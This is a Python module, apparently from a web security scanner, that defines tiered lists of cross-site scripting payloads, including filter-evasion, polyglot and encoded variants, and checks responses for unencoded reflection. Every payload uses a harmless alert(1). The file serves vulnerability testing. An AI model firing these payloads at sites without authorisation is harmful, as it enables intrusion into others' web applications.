"""
XSS Attack Module — Reflected, Stored, and DOM-based Cross-Site Scripting detection.
"""
from .base_attack import BaseAttack, AttackResult
from ..models import Severity, FindingSource


class XSSAttack(BaseAttack):
    name = "xss"
    display_name = "Cross-Site Scripting (XSS)"
    cwe_id = "CWE-79"
    owasp_category = "A03:2021 Injection"
    finding_source = FindingSource.ATTACK_XSS

    # Tiered payloads by mutation level
    PAYLOADS = {
        "low": [
            '<script>alert(1)</script>',
            '"><img src=x onerror=alert(1)>',
            "javascript:alert(1)",
            '<svg onload=alert(1)>',
        ],
        "medium": [
            '<script>alert(1)</script>',
            '"><img src=x onerror=alert(1)>',
            "javascript:alert(1)",
            '<svg onload=alert(1)>',
            '<img src=x onerror="alert(1)">',
            '"><script>alert(String.fromCharCode(88,83,83))</script>',
            "<body onload=alert(1)>",
            '"><iframe src="javascript:alert(1)">',
            "'-alert(1)-'",
            '<details open ontoggle=alert(1)>',
            '{{constructor.constructor("return alert(1)")()}}',
            '<math><mtext><table><mglyph><style><!--</style><img src=x onerror=alert(1)>',
        ],
        "high": [
            '<script>alert(1)</script>',
            '"><img src=x onerror=alert(1)>',
            "javascript:alert(1)",
            '<svg onload=alert(1)>',
            '<img src=x onerror="alert(1)">',
            '"><script>alert(String.fromCharCode(88,83,83))</script>',
            '<img/src/onerror=alert(1)>',
            '<svg/onload=alert(1)>',
            '"><details/open/ontoggle=alert(1)>',
            'jaVasCript:/*-/*`/*\\`/*\'/*"/**/(/* */oNcliCk=alert(1) )//',
            '<img src=x:alert(alt) onerror=eval(src) alt=1>',
            '"><input autofocus onfocus=alert(1)>',
            '<marquee onstart=alert(1)>',
            '<video><source onerror="alert(1)">',
            '<style>@keyframes x{}</style><div style="animation-name:x" onanimationstart=alert(1)>',
            '\\u003cscript\\u003ealert(1)\\u003c/script\\u003e',
            '%3Cscript%3Ealert(1)%3C/script%3E',
            '<a href="data:text/html,<script>alert(1)</script>">click</a>',
        ],
    }

    def get_payloads(self, mutation_level: str = "medium") -> list[str]:
        return self.PAYLOADS.get(mutation_level, self.PAYLOADS["medium"])

    def detect_vulnerability(self, result: AttackResult, payload: str) -> bool:
        """Detect XSS by checking if payload is reflected unencoded."""
        if not result.response_body:
            return False

        body = result.response_body

        # Direct reflection (most reliable)
        if payload in body:
            result.evidence = f"XSS payload reflected unencoded in response"
            return True

        # Check for partial reflection of key XSS markers
        xss_markers = [
            "<script>", "onerror=", "onload=", "onclick=",
            "javascript:", "onfocus=", "ontoggle=",
        ]
        for marker in xss_markers:
            if marker in payload.lower() and marker in body.lower():
                result.evidence = f"XSS marker '{marker}' reflected in response"
                return True

        # Check if the page reflects input without proper encoding
        # (simple version — check for angle brackets in response near our input)
        clean_payload = payload.replace("<", "").replace(">", "")[:20]
        if clean_payload and clean_payload in body and "<" in body[body.index(clean_payload) - 5:body.index(clean_payload) + len(clean_payload) + 50]:
            result.evidence = "Input reflected with HTML context — potential XSS"
            return True

        return False

    def _assess_severity(self, result: AttackResult) -> Severity:
        if "reflected unencoded" in (result.evidence or ""):
            return Severity.HIGH
        return Severity.MEDIUM
